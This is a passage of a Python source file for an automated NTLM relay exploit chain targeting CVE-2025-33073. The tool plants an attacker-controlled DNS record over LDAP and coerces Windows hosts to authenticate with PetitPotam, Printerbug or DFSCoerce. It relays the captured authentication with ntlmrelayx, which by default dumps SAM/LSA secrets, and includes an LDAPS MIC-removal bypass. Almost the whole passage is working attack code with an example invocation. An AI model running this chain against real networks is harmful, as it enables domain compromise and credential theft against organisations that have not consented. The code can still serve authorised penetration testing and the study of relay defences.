        if result.returncode == 0 and "--remove-mic-partial" in result.stdout:
            log("INFO", "ok", "Forked impacket with --remove-mic-partial available", C.GREEN)
            return True
    except (OSError, subprocess.TimeoutExpired, FileNotFoundError):
        pass

    log("INFO", ">>", "Installing forked impacket (decoder-it/impacket-partial-mic)...")
    try:
        subprocess.run(
            [str(venv_python), "-m", "pip", "install", "--upgrade",
             "git+https://github.com/decoder-it/impacket-partial-mic.git#egg=impacket"],
            check=True, capture_output=True, text=True
        )
        log("INFO", "ok", "Forked impacket installed", C.GREEN)
        return True
    except subprocess.CalledProcessError as e:
        log("FAIL", "!!", f"Forked impacket install failed: {e.stderr[:200]}", C.RED)
        return False


# ═══════════════════════════════════════════════
# Step 1: DNS record via LDAP
# ═══════════════════════════════════════════════
def _dnstool_base_cmd():
    """Decide how to invoke dnstool.

    Prefer `python -m dnstool` (works when dnstool is installed as a package,
    e.g. via pipx/pip like the original tool assumes).  Fall back to a
    dnstool.py script sitting next to this file."""
    try:
        probe = subprocess.run(
            [sys.executable, "-c", "import dnstool"],
            capture_output=True, timeout=15
        )
        if probe.returncode == 0:
            return [sys.executable, "-m", "dnstool"], "installed module (python -m dnstool)"
    except Exception:
        pass

    script_dir = Path(__file__).parent.absolute()
    dnstool_path = script_dir / "dnstool.py"
    if dnstool_path.exists():
        return [sys.executable, str(dnstool_path)], f"script ({dnstool_path})"

    return None, None


def run_dnstool(user, password, attacker_ip, dns_ip, dc_fqdn, legacy=False):
    log_step(1, "ADD DNS RECORD VIA LDAP")

    log("LDAP", ">>", f"Authenticating to DC {C.BOLD}{dc_fqdn}{C.RST} as {C.BOLD}{user}{C.RST}")
    log("LDAP", ">>", f"Adding A record: {C.YELLOW}{STATIC_DNS_RECORD}{C.RST} -> {C.WHITE}{attacker_ip}{C.RST}")
    log("DNS", "..", f"DNS server for the update: {dns_ip}")

    base_cmd, source = _dnstool_base_cmd()
    if base_cmd is None:
        log("FAIL", "!!", "dnstool not found as an installed module, and no dnstool.py next to this script", C.RED)
        log("FAIL", "..", "Install it (pip install dnstool) or place dnstool.py beside this script.", C.YELLOW)
        log_result("DNS record addition", False, "dnstool missing")
        sys.exit(1)
    log("LDAP", "..", f"Using dnstool via: {source}")

    dnstool_args = [
        "-u", user, "-p", password,
        "-a", "add", "-r", STATIC_DNS_RECORD,
        "-d", attacker_ip, "-dns-ip", dns_ip,
    ]
    if legacy:
        dnstool_args.append("--legacy")
        log("LDAP", "..", f"Passing {C.YELLOW}--legacy{C.RST} flag to dnstool")
    dnstool_args.append(dc_fqdn)
    cmd = base_cmd + dnstool_args

    # Log the command with the password masked
    safe_cmd = " ".join("***" if i > 0 and cmd[i - 1] == "-p" else part
                        for i, part in enumerate(cmd))
    log("LDAP", ">>", f"cmd: {C.DIM}{safe_cmd}{C.RST}")

    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        stdout = result.stdout.strip()
        stderr = result.stderr.strip()

        if stdout:
            for line in stdout.splitlines():
                log("LDAP", "<<", line)
        if stderr:
            for line in stderr.splitlines():
                log("LDAP", "<<", f"{C.YELLOW}{line}{C.RST}")

        combined = (stdout + stderr).lower()

        # dnstool can print "LDAP operation failed" and STILL exit 0 — check both.
        if result.returncode != 0 or "ldap operation failed" in combined:
            log("LDAP", "!!", f"dnstool FAILED (rc={result.returncode})", C.RED)
            if "invalid credentials" in combined:
                log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} LDAP bind failed: bad username or password {C.RST}", C.RED)
            elif "connection refused" in combined or "unreachable" in combined:
                log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} Cannot reach DC on LDAP (389/636). Firewall? {C.RST}", C.RED)
            elif "access denied" in combined or "insufficient" in combined:
                log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} User lacks permission to add DNS records {C.RST}", C.RED)
            log_result("DNS record addition", False, "dnstool error")
            sys.exit(1)

        if "already exists" in combined:
            log("WARN", "!!", "Record already exists. This is OK if it points to your attacker IP.", C.YELLOW)
            log("WARN", "..", "If it points elsewhere, delete it first with dnstool -a remove", C.YELLOW)
            log_result("DNS record addition", True, "record already existed")
        else:
            log("LDAP", "ok", "DNS record added via LDAP successfully", C.GREEN)
            log_result("DNS record addition", True)

    except subprocess.TimeoutExpired:
        log("LDAP", "!!", "dnstool timed out (60s). DC may be unreachable.", C.RED)
        log_result("DNS record addition", False, "timeout")
        sys.exit(1)


# ═══════════════════════════════════════════════
# Step 2: DNS propagation check (cross-platform)
# ═══════════════════════════════════════════════
def dns_resolve(record, dns_ip):
    """Resolve a DNS record using dnspython (cross-platform, no dig needed)."""
    try:
        import dns.resolver
        resolver = dns.resolver.Resolver()
        resolver.nameservers = [dns_ip]
        resolver.lifetime = 5
        answers = resolver.resolve(record, "A")
        return [str(rdata) for rdata in answers]
    except Exception:
        pass

    # Fallback: try dig on Linux, nslookup on Windows
    if IS_WINDOWS:
        try:
            result = subprocess.run(
                ["nslookup", record, dns_ip],
                capture_output=True, text=True, timeout=5
            )
            # Parse nslookup output for Address lines after the server section
            lines = result.stdout.strip().splitlines()
            addresses = []
            past_server = False
            for line in lines:
                if "Name:" in line:
                    past_server = True
                if past_server and "Address" in line:
                    parts = line.split(":")
                    if len(parts) >= 2:
                        addr = parts[-1].strip()
                        if addr and addr != dns_ip:
                            addresses.append(addr)
            return addresses if addresses else None
        except Exception:
            return None
    else:
        try:
            result = subprocess.run(
                ["dig", "+short", record, f"@{dns_ip}"],
                capture_output=True, text=True, timeout=5
            )
            # dig +short can return multiple lines (one per answer)
            addresses = [l.strip() for l in result.stdout.strip().splitlines() if l.strip()]
            return addresses if addresses else None
        except Exception:
            return None


def wait_for_dns_record(record, dns_ip, timeout=60):
    log_step(2, "DNS PROPAGATION CHECK")
    timeout = int(timeout)

    log("DNS", ">>", f"Querying {C.BOLD}{dns_ip}{C.RST} for {C.YELLOW}{record}{C.RST}")
    log("DNS", "..", f"Timeout: {timeout}s, polling every 2s")

    start_time = time.time()
    attempts = 0
    while time.time() - start_time < timeout:
        attempts += 1
        elapsed = time.time() - start_time

        addresses = dns_resolve(record, dns_ip)
        if addresses:
            resolved = ", ".join(addresses)
            log("DNS", "<<", f"Resolved to {C.GREEN}{C.BOLD}{resolved}{C.RST} (attempt {attempts}, {elapsed:.1f}s)")
            log_result("DNS propagation", True, f"{resolved} after {elapsed:.1f}s")
            return True
        else:
            if attempts <= 3 or attempts % 5 == 0:
                log("DNS", "<<", f"Not yet (attempt {attempts}, {elapsed:.1f}s)", C.DIM)

        time.sleep(2)

    log("DNS", "!!", f"Record never resolved after {timeout}s / {attempts} attempts", C.RED)
    log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} DNS propagation failed. The coercion callback won't reach you. {C.RST}")
    log("FAIL", "..", "Common causes: record not actually added, LDAP auth worked but update was rejected,", C.RED)
    log("FAIL", "..", "or the DC's DNS zone doesn't allow dynamic updates from this user.", C.RED)
    log_result("DNS propagation", False, "timeout")
    return False


# ═══════════════════════════════════════════════
# Step 3: ntlmrelayx listener
# ═══════════════════════════════════════════════
def start_ntlmrelayx(target, custom_command=None, socks=False, smb_signing=False,
                      dc_ip=None, dc_fqdn=None, dns_ip=None, relay_debug=False,
                      self_relay=False):
    log_step(3, "START NTLMRELAYX LISTENER")

    # On Windows, handle port 445 conflict
    check_and_free_port_445()

    # Pre-flight: is 445 already in use?
    if check_port("127.0.0.1", 445):
        log("SMB", "!!", f"{C.BG_RED}{C.WHITE} Port 445 is ALREADY BOUND on this host! {C.RST}", C.RED)
        log("SMB", "!!", "ntlmrelayx will fail to bind. Kill whatever is using 445 first.", C.RED)
        if IS_WINDOWS:
            log("SMB", "..", "Run: netstat -ano | findstr :445", C.YELLOW)
        else:
            log("SMB", "..", "Run: sudo ss -tlnp sport = 445", C.YELLOW)
        log_result("ntlmrelayx bind :445", False, "port conflict")
        sys.exit(1)
    else:
        log("SMB", "ok", "Port 445 is free on attacker (good)", C.GREEN)

    if smb_signing:
        # Original behavior: LDAPS relay against the DC needs the decoder-it
        # fork's --remove-mic-partial flag (NOT stock impacket's --remove-mic).
        log("RELAY", ">>", f"Mode: {C.MAG}{C.BOLD}SMB signing bypass (LDAPS relay, --remove-mic-partial){C.RST}")
        if not ensure_forked_impacket():
            log("FAIL", "!!", "Cannot proceed without forked impacket.", C.RED)
            log("FAIL", "..", "Install manually: pip install git+https://github.com/decoder-it/impacket-partial-mic.git", C.YELLOW)
            log_result("Forked impacket", False, "missing")
            sys.exit(1)

        ldaps_target = dc_ip or dc_fqdn or dns_ip
        if not ldaps_target.startswith("ldaps://"):
            ldaps_target = f"ldaps://{ldaps_target}"

        log("RELAY", ">>", f"Relay target: {C.BOLD}{ldaps_target}{C.RST} (LDAPS)")
        log("LDAP", "..", "Relay will forward captured NTLM auth to DC over LDAPS")

        ldaps_host = ldaps_target.replace("ldaps://", "")
        if check_port(ldaps_host, 636):
            log("LDAP", "ok", f"{ldaps_host}:636 (LDAPS) is reachable", C.GREEN)
        else:
            log("LDAP", "!!", f"{ldaps_host}:636 (LDAPS) is NOT reachable", C.RED)
            log_result("LDAPS reachability", False, f"{ldaps_host}:636 closed")

        relay_bin = find_ntlmrelayx()
        if not relay_bin:
            log("FAIL", "!!", "No ntlmrelayx binary found on PATH or in venv", C.RED)
            log_result("ntlmrelayx binary", False, "not found")
            sys.exit(1)
        log("SMB", "ok", f"Using relay binary: {relay_bin}")

        if IS_WINDOWS and relay_bin.endswith(".py"):
            cmd = [
                VENV_PYTHON, relay_bin, "-t", ldaps_target,
                "--no-multirelay", "-i", "-smb2support",
                "--remove-mic-partial", "--keep-relaying"
            ]
        else:
            cmd = [
                relay_bin, "-t", ldaps_target,
                "--no-multirelay", "-i", "-smb2support",
                "--remove-mic-partial", "--keep-relaying"
            ]
        if relay_debug:
            cmd.append("-debug")
            log("RELAY", "..", "NTLM debug output enabled (-debug)")
    else:
        log("RELAY", ">>", f"Mode: {C.BLUE}{C.BOLD}Standard SMB relay{C.RST}")

        # ntlmrelayx expects a URI scheme; bare hostnames get smb://
        if "://" not in target:
            log("RELAY", "..", "No scheme in relay target, assuming smb://")
            target = f"smb://{target}"
        log("RELAY", ">>", f"Relay target: {C.BOLD}{target}{C.RST}")

        relay_host = target
        for prefix in ["smb://", "ldaps://", "ldap://", "http://", "https://"]:
            relay_host = relay_host.replace(prefix, "")
        relay_host = relay_host.split("/")[0]

        if check_port(relay_host, 445):
            log("SMB", "ok", f"Relay target {relay_host}:445 is reachable", C.GREEN)
        else:
            log("SMB", "!!", f"Relay target {relay_host}:445 is NOT reachable. Relay will fail!", C.RED)
            log_result("Relay target reachability", False, f"{relay_host}:445 closed")

        log("SMB", ">>", f"Checking SMB signing on relay target {relay_host}...")
        nxc_bin = check_tool("nxc")
        if nxc_bin:
            try:
                sr = subprocess.run([nxc_bin, "smb", relay_host], capture_output=True, text=True, timeout=15)
                for line in sr.stdout.strip().splitlines():
                    log("SMB", "<<", line)
                    bm = re.search(r"Build (\d+)", line)
                    if bm:
                        log("SMB", "..", f"Target build: {C.BOLD}{bm.group(1)}{C.RST} — if it carries a June 2025 or later "
                            "cumulative update, CVE-2025-33073 is patched on it.")
                    low = line.lower().replace(" ", "")
                    if "signing:true" in low:
                        log("SMB", "!!", f"{C.BG_RED}{C.WHITE} SMB SIGNING IS ON. Relay to this target will be rejected! {C.RST}")
                        log("FAIL", "..", "You need a different relay target, or use --smb-signing-is-on for LDAPS relay.", C.RED)
                        log_result("Relay target signing check", False, "signing enabled")
                    elif "signing:false" in low:
                        log("SMB", "ok", f"SMB signing is {C.GREEN}{C.BOLD}OFF{C.RST} on relay target (good for relay)", C.GREEN)
                        log_result("Relay target signing check", True, "signing disabled")
            except Exception as e:
                log("WARN", "!!", f"Could not check signing: {e}", C.YELLOW)

        relay_bin = find_ntlmrelayx()
        if not relay_bin:
            log("FAIL", "!!", "No ntlmrelayx binary found on PATH or in venv", C.RED)
            log_result("ntlmrelayx binary", False, "not found")
            sys.exit(1)
        log("SMB", "ok", f"Using relay binary: {relay_bin}")

        if IS_WINDOWS and relay_bin.endswith(".py"):
            cmd = [VENV_PYTHON, relay_bin, "-t", target, "-smb2support"]
        else:
            cmd = [relay_bin, "-t", target, "-smb2support"]
        if self_relay:
            # Stock impacket is correct for SMB-to-SMB reflection (that's what the
            # public PoC uses).  The fork's --remove-mic-partial is only needed for
            # the LDAPS path and can break the local-context handshake here.
            log("RELAY", "..", f"Self-relay (CVE-2025-33073) over SMB: stock impacket, {C.BOLD}no{C.RST} MIC removal")
        if relay_debug:
            cmd.append("-debug")
            log("RELAY", "..", "NTLM debug output enabled (-debug)")
        if custom_command:
            cmd.extend(["-c", custom_command])
            log("RELAY", "..", f"Custom command on relay: {custom_command}")
        else:
            log("RELAY", "..", "Default action: secretsdump (dump SAM/LSA)")
        if socks:
            cmd.append("-socks")
            log("RELAY", "..", "SOCKS proxy enabled")

    log("SMB", ">>", f"Launch: {C.DIM}{' '.join(cmd)}{C.RST}")
    # stderr merged into stdout: one pipe, no deadlock, RelayMonitor sees everything.
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    log("SMB", "ok", f"ntlmrelayx started (PID {proc.pid})")
    log("SMB", "..", f"Listening on :445 for inbound NTLM auth...")
    log_result("ntlmrelayx started", True, f"PID {proc.pid}")

    monitor = RelayMonitor(proc, is_ldaps_mode=smb_signing)
    monitor.start()

    return proc, monitor


# ═══════════════════════════════════════════════
# Step 4: Authentication coercion
# ═══════════════════════════════════════════════
def run_coercion(target_ip, domain, user, password, method="PetitPotam", listener=None):
    log_step(4, f"TRIGGER COERCION ({method.upper()})")

    # listener=None means the real attack: use the marshalled reflection name.
    # A plain listener (attacker IP) is used by --coercion-selftest to prove transport.
    cb_listener = listener if listener else STATIC_DNS_RECORD

    rpc_svc = {"PetitPotam": "MS-EFSRPC (EFS)", "Printerbug": "MS-RPRN (Print Spooler)",
               "DFSCoerce": "MS-DFSNM (DFS)"}.get(method, "Unknown")
    log("RPC", ">>", f"Method: {C.MAG}{C.BOLD}{method}{C.RST} using {rpc_svc}")
    log("RPC", ">>", f"Coercion target: {C.BOLD}{target_ip}{C.RST}")
    log("RPC", ">>", f"Callback listener: {C.YELLOW}{cb_listener}{C.RST}" + (" (self-test: plain IP)" if listener else ""))

    # Pre-flight: auth check
    nxc_bin = check_tool("nxc")
    if nxc_bin:
        log("SMB", ">>", f"Pre-flight: verifying creds against coercion target...")
        try:
            ar = subprocess.run(
                [nxc_bin, "smb", target_ip, "-d", domain, "-u", user, "-p", password],
                capture_output=True, text=True, timeout=15
            )
            for line in ar.stdout.strip().splitlines():
                log("SMB", "<<", line)
                if "[-]" in line and "[+]" not in line:
                    log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} Auth FAILED to coercion target. Coercion won't trigger! {C.RST}")
                    log_result("Coercion target auth", False, "bad creds or access denied")
                elif "[+]" in line:
                    log("SMB", "ok", "Creds valid on coercion target", C.GREEN)
                    log_result("Coercion target auth", True)
        except Exception as e:
            log("WARN", "!!", f"Auth pre-flight error: {e}", C.YELLOW)

    if check_port(target_ip, 135):
        log("RPC", "ok", f"{target_ip}:135 (RPC endpoint mapper) reachable", C.GREEN)
    else:
        log("RPC", "!!", f"{target_ip}:135 is closed. Coercion may fail!", C.RED)

    if check_port(target_ip, 445):
        log("SMB", "ok", f"{target_ip}:445 (SMB, used by coercion transport) reachable", C.GREEN)
    else:
        log("SMB", "!!", f"{target_ip}:445 closed. Coercion cannot reach the target!", C.RED)

    if method == "Printerbug":
        log("RPC", "..", "Printerbug requires Print Spooler service running on target")
    elif method == "PetitPotam":
        log("RPC", "..", "PetitPotam targets EFS (Encrypting File System) RPC interface")
        log("RPC", "..", "Patched on some DCs (KB5005413+). If patched, try DFSCoerce or Printerbug.")
    elif method == "DFSCoerce":
        log("RPC", "..", "DFSCoerce targets DFS Namespace service. Less commonly patched.")

    # Build the nxc coercion command as a list (no shell=True) so passwords
    # with special characters work on both Linux and Windows.
    if not nxc_bin:
        log("FAIL", "!!", "nxc not found, cannot trigger coercion", C.RED)
        log_result("Coercion trigger", False, "nxc missing")
        return

    cmd_list = [
        nxc_bin, "smb", target_ip,
        "-d", domain,
        "-u", user,
        "-p", password,
        "-M", "coerce_plus",
        "-o", f"M={method}", f"L={cb_listener}"
    ]
    log("RPC", ">>", f"cmd: nxc smb {target_ip} -d {domain} -u {user} -M coerce_plus -o M={method} L=...")

    log("RPC", ">>", f"{C.BOLD}Firing coercion now...{C.RST}")
    proc = subprocess.Popen(
        cmd_list,
        stdout=subprocess.PIPE, stderr=subprocess.PIPE
    )

    try:
        stdout, stderr = proc.communicate(timeout=30)
        stdout_s = stdout.decode(errors="replace").strip()
        stderr_s = stderr.decode(errors="replace").strip()

        if stdout_s:
            log("RPC", "<<", f"--- coercion output ---")
            for line in stdout_s.splitlines():
                if "STATUS_ACCESS_DENIED" in line or "ERROR" in line.upper():
                    log("RPC", "!!", line, C.RED)
                elif "SUCCESS" in line.upper() or "[+]" in line:
                    log("RPC", "ok", line, C.GREEN)
                else:
                    log("RPC", "<<", line)

        if stderr_s:
            for line in stderr_s.splitlines():
                log("RPC", "!!", line, C.YELLOW)

        combined = stdout_s + stderr_s
        if "STATUS_ACCESS_DENIED" in combined:
            log("FAIL", "!!", f"{C.BG_RED}{C.WHITE} Coercion DENIED. The RPC method may be patched or blocked. {C.RST}")
            log("FAIL", "..", "Try a different method: -M Printerbug or -M DFSCoerce", C.YELLOW)
            log_result("Coercion trigger", False, "access denied")
        elif "STATUS_OBJECT_NAME_NOT_FOUND" in combined:
            log("FAIL", "!!", "RPC interface not found. Service may not be running.", C.RED)
            log_result("Coercion trigger", False, "service not found")
        elif proc.returncode != 0:
            log("WARN", "!!", f"nxc exited with code {proc.returncode}", C.YELLOW)
            log_result("Coercion trigger", False, f"exit code {proc.returncode}")
        else:
            log("RPC", "ok", "Coercion command completed", C.GREEN)
            log_result("Coercion trigger", True)

    except subprocess.TimeoutExpired:
        proc.kill()
        proc.communicate()  # reap the process so it doesn't linger as a zombie
        log("RPC", "!!", "Coercion command timed out (30s)", C.RED)
        log_result("Coercion trigger", False, "timeout")

    log("SMB", "..", "Waiting 10s for NTLM callback to arrive at :445...")
    time.sleep(10)


# ═══════════════════════════════════════════════
# Final summary
# ═══════════════════════════════════════════════
def print_summary(relay_monitor=None):
    print(f"\n{C.BOLD}{C.WHITE}{'='*60}{C.RST}")
    print(f"  {C.BOLD}{C.WHITE}CHAIN SUMMARY{C.RST}")
    print(f"{C.BOLD}{C.WHITE}{'='*60}{C.RST}")

    all_pass = True
    for step, passed, detail in CHAIN_LOG:
        c = C.GREEN if passed else C.RED
        icon = "+" if passed else "x"
        line = f"  {c}{icon} {step}{C.RST}"
        if detail:
            line += f" {C.DIM}({detail}){C.RST}"
        print(line)
        if not passed:
            all_pass = False

    if relay_monitor:
        print()
        print(f"  {C.BOLD}{C.WHITE}RELAY DIAGNOSIS{C.RST}")
        stage_name = relay_monitor.STAGE_NAMES.get(relay_monitor.stage, "Unknown")
        stage_color = C.GREEN if relay_monitor.stage >= RelayMonitor.STAGE_RELAY_AUTH else C.YELLOW if relay_monitor.stage >= RelayMonitor.STAGE_CALLBACK else C.RED
        print(f"  Relay reached: {stage_color}{C.BOLD}{stage_name}{C.RST}")
        print()
        for msg, color in relay_monitor.get_diagnosis():
            print(f"  {color}  {msg}{C.RST}")
    elif all_pass:
        print()
        print(f"  {C.DIM}  (Relay output was not monitored){C.RST}")

    if not all_pass:
        print()
        first_fail = next((s for s, p, d in CHAIN_LOG if not p), None)
        print(f"  {C.RED}{C.BOLD}Chain broke at: {first_fail}{C.RST}")
        print(f"  {C.DIM}  Fix the first failure above and re-run.{C.RST}")
    print()


# ═══════════════════════════════════════════════
# Main
# ═══════════════════════════════════════════════
def main():
    parser = argparse.ArgumentParser(
        description="NTLM relay exploit chain with full protocol tracing (cross-platform)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""{C.BOLD}Example:{C.RST}
  python smbgg.py \\
    -u "CORP\\\\jsmith" \\
    -p "Summer2025!" \\
    -a 192.168.1.50 \\
    --dns-ip 10.10.10.1 \\
    --dc-fqdn dc01.corp.local \\
    --relay-target srv01.corp.local \\
    --coerce-target 10.10.10.20 \\
    -M PetitPotam
"""
    )
    parser.add_argument("-u", "--username", required=True, help="DOMAIN\\\\user")
    parser.add_argument("-p", "--password", required=True, help="Password")
    parser.add_argument("-a", "--attacker-ip", required=True, help="Your attacker IP")
    parser.add_argument("--dns-ip", required=True, help="DC IP (DNS server)")
    parser.add_argument("--dc-fqdn", help="DC FQDN (e.g. dc01.corp.local)")
    parser.add_argument("--dc-ip", help="DC IP (if no FQDN)")
    parser.add_argument("--relay-target", "--target", dest="relay_target", required=True,
                        help="FQDN of the machine the captured NTLM auth is forwarded TO "
                             "(original flag --target also works)")
    parser.add_argument("--coerce-target", "--target-ip", dest="coerce_target", required=True,
                        help="IP of the machine you trigger to authenticate back to you "
                             "(original flag --target-ip also works)")
    parser.add_argument("--custom-command", help="Custom command instead of secretsdump")
    parser.add_argument("--socks", action="store_true",
                        help="Hold the relayed session open as a SOCKS proxy on :1080")
    parser.add_argument("--smb-signing-is-on", "--smb-signing", dest="smb_signing_is_on",
                        action="store_true",
                        help="Switch to LDAPS relay with --remove-mic-partial when the relay "
                             "target has SMB signing on (original flag --smb-signing also works)")
    parser.add_argument("-M", "--method", default="PetitPotam",
                        choices=["PetitPotam", "Printerbug", "DFSCoerce"])
    parser.add_argument("--capture", action="store_true", help="Run packet capture in background")
    parser.add_argument("--relay-debug", action="store_true",
                        help="Pass -debug to ntlmrelayx for full NTLM message-level output")
    parser.add_argument("--no-debug", action="store_true", help="Suppress debug output")
    parser.add_argument("--skip-dns", action="store_true",
                        help="Skip DNS record injection and propagation check (use when record is already planted)")
    parser.add_argument("--legacy", action="store_true",
                        help="Pass --legacy flag to dnstool (needed for some environments)")
    parser.add_argument("--reflection-host", metavar="HOSTNAME",
                        help="Coercion listener hostname: register <host>1UWhRC... (lowercase) "
                             "in AD DNS instead of localhost1UWhRC... Use the target computer "
                             "NetBIOS name, e.g. SRV1 for srv11UWhRC... "
                             "(per Synacktiv CVE-2025-33073 analysis)")
    parser.add_argument("--coercion-selftest", action="store_true",
                        help="Before the real coercion, fire one test coercion with a plain listener "
                             "(attacker IP) to prove the callback path works. Isolates DNS-record/"
                             "patch problems from transport problems.")
    args = parser.parse_args()

    global DEBUG, STATIC_DNS_RECORD
    if args.no_debug:
        DEBUG = False

    if not args.dc_fqdn and not args.dc_ip:
        parser.error("Either --dc-fqdn or --dc-ip must be provided")

    # Validate up front — the coercion step splits on the backslash and a bad
    # format would otherwise crash mid-chain with ntlmrelayx already running.
    if "\\" not in args.username:
        parser.error("Username must be in DOMAIN\\user format (e.g. CORP\\jsmith)")

    try:
        STATIC_DNS_RECORD = reflection_dns_label(args.reflection_host)
    except ValueError as e:
        parser.error(str(e))

    dc_identifier = args.dc_fqdn or args.dc_ip

    # Platform notice
    if IS_WINDOWS:
        log("INFO", "..", f"Running on {C.YELLOW}Windows{C.RST} ({platform.version()})")
        log("INFO", "..", "Port 445 conflict will be handled automatically if running as admin.")
    else:
        log("INFO", "..", f"Running on {C.GREEN}Linux{C.RST} ({platform.version()})")

    print_flow_diagram(args)

    # ── Environment overview ──
    log_step(0, "ENVIRONMENT CHECK")
    log("INFO", "..", "Parsed arguments:")
    log_params({
        "username": args.username,
        "attacker_ip": args.attacker_ip,
        "dns_ip": args.dns_ip,
        "dc_fqdn": args.dc_fqdn or "(not set)",
        "dc_ip": args.dc_ip or "(not set)",
        "relay_target": args.relay_target,
        "coerce_target": args.coerce_target,
        "method": args.method,
        "reflection_label": STATIC_DNS_RECORD + (" (default)" if not args.reflection_host else f" (from --reflection-host {args.reflection_host})"),
        "smb_signing_is_on": args.smb_signing_is_on,
        "platform": "Windows" if IS_WINDOWS else "Linux",
    })

    # Tool check
    relay_bin = find_ntlmrelayx()
    if relay_bin:
        log("INFO", "ok", f"ntlmrelayx found as: {relay_bin}")
    else:
        log("WARN", "!!", "ntlmrelayx NOT FOUND", C.RED)
    check_tool("nxc")
    if IS_WINDOWS:
        # dig is optional on Windows since we use dnspython
        log("INFO", "..", "DNS resolution will use dnspython (dig not required on Windows)")
    else:
        check_tool("dig")

    # Resolve relay target
    relay_host = args.relay_target
    for prefix in ["smb://", "ldaps://", "ldap://"]:
        relay_host = relay_host.replace(prefix, "")
    relay_host = relay_host.split("/")[0]
    is_self_relay = False
    try:
        resolved = socket.gethostbyname(relay_host)
        log("DNS", "ok", f"Relay target {relay_host} resolves to {resolved}")
        if resolved == args.coerce_target:
            is_self_relay = True
            log("INFO", "..", f"Relay target == coercion target (self-relay / reflection).  "
                f"This is the intended CVE-2025-33073 attack pattern.")
    except socket.gaierror:
        log("DNS", "!!", f"Cannot resolve relay target {relay_host}", C.RED)

    # If self-relay detected, just note it — stock impacket is correct for the
    # SMB-to-SMB reflection path.  The forked impacket is only needed for the
    # LDAPS (--smb-signing-is-on) path and is checked there.
    if is_self_relay:
        log("INFO", "..", f"{C.BOLD}Self-relay confirmed. Standard SMB reflection path (stock impacket).{C.RST}")

    port_scan(args.dns_ip, "DC/DNS")
    if args.coerce_target != args.dns_ip:
        port_scan(args.coerce_target, "Coercion target")

    # Resources tracked for guaranteed cleanup (no orphans holding :445)
    pcap = None
    conn_monitor = None
    ntlmrelay_proc = None
    relay_monitor = None

    try:
        # ── Optional packet capture ──
        if args.capture:
            pcap = PacketCapture()
            pcap.start()

        # ── Connection monitor ──
        conn_monitor = ConnectionMonitor()
        conn_monitor.start()

        # ── Execute chain ──
        # Domain name is needed by both the skip and non-skip DNS paths
        if args.dc_fqdn:
            domain_name = ".".join(args.dc_fqdn.split(".")[1:])
        else:
            domain_name = args.username.split("\\")[0].lower()
            log("WARN", "..", f"Using inferred domain '{domain_name}' from username. "
                "If incorrect, provide --dc-fqdn.", C.YELLOW)

        if args.skip_dns:
            log_step(1, "DNS RECORD INJECTION — SKIPPED")
            log("INFO", ">>", f"{C.YELLOW}--skip-dns{C.RST} flag set. Assuming DNS record is already in place.", C.YELLOW)

            # Still verify: a missing or stale record is the #1 silent killer here.
            full_record = f"{STATIC_DNS_RECORD}.{domain_name}"
            log("DNS", ">>", f"One-shot check: resolving {C.YELLOW}{full_record}{C.RST} against {args.dns_ip}")
            addresses = dns_resolve(full_record, args.dns_ip)
            if not addresses:
                log("DNS", "!!", f"{C.BG_RED}{C.WHITE} Record does NOT resolve. The coercion callback will never arrive! {C.RST}", C.RED)
                log("DNS", "..", "Re-run without --skip-dns to plant it, or check the label character-for-character.", C.YELLOW)
                log_result("DNS record present", False, "no resolution")
            elif args.attacker_ip not in addresses:
                log("DNS", "!!", f"Record resolves to {C.RED}{', '.join(addresses)}{C.RST} but attacker IP is {C.BOLD}{args.attacker_ip}{C.RST}", C.RED)
                log("DNS", "..", "Stale record pointing elsewhere. Remove and re-add it (dnstool -a remove).", C.YELLOW)
                log_result("DNS record present", False, f"points to {', '.join(addresses)}")
            else:
                log("DNS", "ok", f"Record resolves to attacker IP {C.GREEN}{args.attacker_ip}{C.RST} (good)", C.GREEN)
                log_result("DNS record present", True, f"-> {args.attacker_ip}")
        else:
            run_dnstool(args.username, args.password, args.attacker_ip, args.dns_ip, dc_identifier, legacy=args.legacy)

            full_record = f"{STATIC_DNS_RECORD}.{domain_name}"
            log("DNS", "..", f"Full record to verify: {C.YELLOW}{full_record}{C.RST}")

            if not wait_for_dns_record(full_record, args.dns_ip, timeout=60):
                print_summary(None)
                sys.exit(1)

        ntlmrelay_proc, relay_monitor = start_ntlmrelayx(
            args.relay_target, args.custom_command, args.socks, args.smb_signing_is_on,
            args.dc_ip, args.dc_fqdn, args.dns_ip, args.relay_debug,
            self_relay=is_self_relay
        )
        time.sleep(5)

        if ntlmrelay_proc.poll() is not None:
            log("SMB", "!!", f"{C.BG_RED}{C.WHITE} ntlmrelayx DIED (exit code {ntlmrelay_proc.returncode}) {C.RST}", C.RED)
            log("SMB", "..", "Usually means port 445 conflict or bad arguments.", C.RED)
            log_result("ntlmrelayx running", False, f"exited {ntlmrelay_proc.returncode}")
            print_summary(relay_monitor)
            sys.exit(1)

        domain, user = args.username.split("\\", 1)

        # ── Optional coercion self-test (differential diagnosis) ──
        if args.coercion_selftest:
            log_step("3b", "COERCION SELF-TEST (differential)")
            log("INFO", "..", "Firing one coercion with a NORMAL listener (your attacker IP).")
            log("INFO", "..", "This callback must ALWAYS arrive — it needs no DNS record and no reflection trick.")
            log("INFO", "..", "Note: ntlmrelayx will try to relay it and FAIL as machine$ — that is expected here.")
            run_coercion(args.coerce_target, domain, user, args.password, args.method,
                         listener=args.attacker_ip)

            # RelayMonitor sees every connection ntlmrelayx handles, even sub-second
            # ones the ss-polling ConnectionMonitor misses.  Check it first.
            got_callback = (args.coerce_target in relay_monitor.connections or
                            any(peer.split(":")[0] == args.coerce_target
                                for peer in conn_monitor.seen))
            if got_callback:
                log("INFO", "ok", f"{C.GREEN}{C.BOLD}Self-test callback arrived — coercion + transport are GOOD.{C.RST}", C.GREEN)
                log("INFO", "..", "If the real (marshalled-name) callback now fails to arrive, the cause is the")
                log("INFO", "..", "DNS record itself or a patched target — NOT the coercion.", C.YELLOW)
                log_result("Coercion self-test (plain listener)", True)
                # Reset the monitor so the final diagnosis reflects ONLY the real
                # coercion — the self-test's own callbacks must not pollute it.
                relay_monitor.connections.clear()
                relay_monitor.errors.clear()
                relay_monitor.relay_attempts = 0
                relay_monitor.relay_failures = 0
                relay_monitor._hinted_network_auth = False
                relay_monitor._hinted_local_ctx = False
